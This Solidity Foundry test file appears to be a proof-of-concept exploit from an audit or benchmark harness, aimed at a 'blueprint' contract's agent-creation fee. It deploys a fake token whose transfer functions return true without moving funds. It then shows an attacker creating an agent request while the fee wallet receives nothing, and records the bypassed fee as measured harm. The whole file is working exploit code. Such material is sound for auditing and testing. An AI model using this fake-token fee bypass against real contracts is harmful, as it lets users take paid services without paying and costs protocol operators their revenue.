// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";
import "forge-std/Test.sol";

contract TrueReturnNoTransferToken_9015_L10_r2 {
    function totalSupply() external pure returns (uint256) { return 0; }
    function balanceOf(address) external pure returns (uint256) { return 0; }
    function transfer(address, uint256) external pure returns (bool) { return true; }
    function allowance(address, address) external pure returns (uint256) { return type(uint256).max; }
    function approve(address, uint256) external pure returns (bool) { return true; }
    function transferFrom(address, address, uint256) external pure returns (bool) { return true; }
}

contract Exploit_9015_L10_r2 is ExhibitHarness {
    address internal constant FEE_WALLET = address(0x7D8be0Dd8915E3511fFDDABDD631812be824f578);

    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_admin_action", 1);

        TrueReturnNoTransferToken_9015_L10_r2 token = new TrueReturnNoTransferToken_9015_L10_r2();
        address attacker = address(0xA77AC);

        _attacker(attacker);
        _protocol(address(blueprint));
        _measureToken(address(token));
        _victim(FEE_WALLET);

        // Owner configures the payment token and a realistic non-zero agent-creation fee.
        blueprint.addPaymentAddress(address(token));
        blueprint.setCreateAgentTokenCost(address(token), 100e18);

        bytes32 pid = bytes32(uint256(0x1234));
        bytes32 requestID;

        vm.prank(attacker);
        requestID = blueprint.createAgentWithToken(
            pid,
            "base64Proposal",
            address(0),
            "https://example.com",
            address(token)
        );

        // The fee gate is bypassed: agent request exists even though no tokens moved.
        assertTrue(requestID != bytes32(0), "agent request not created");
        assertEq(blueprint.getLatestDeploymentRequestID(attacker), requestID, "request not recorded");
        assertEq(token.balanceOf(FEE_WALLET), 0, "fee wallet unexpectedly received tokens");

        // Record the bypassed fee as the measured harm.
        _impact("fee_bypassed_amount", 100e18);
        _impact("agent_created_without_payment", 1);
    }
}

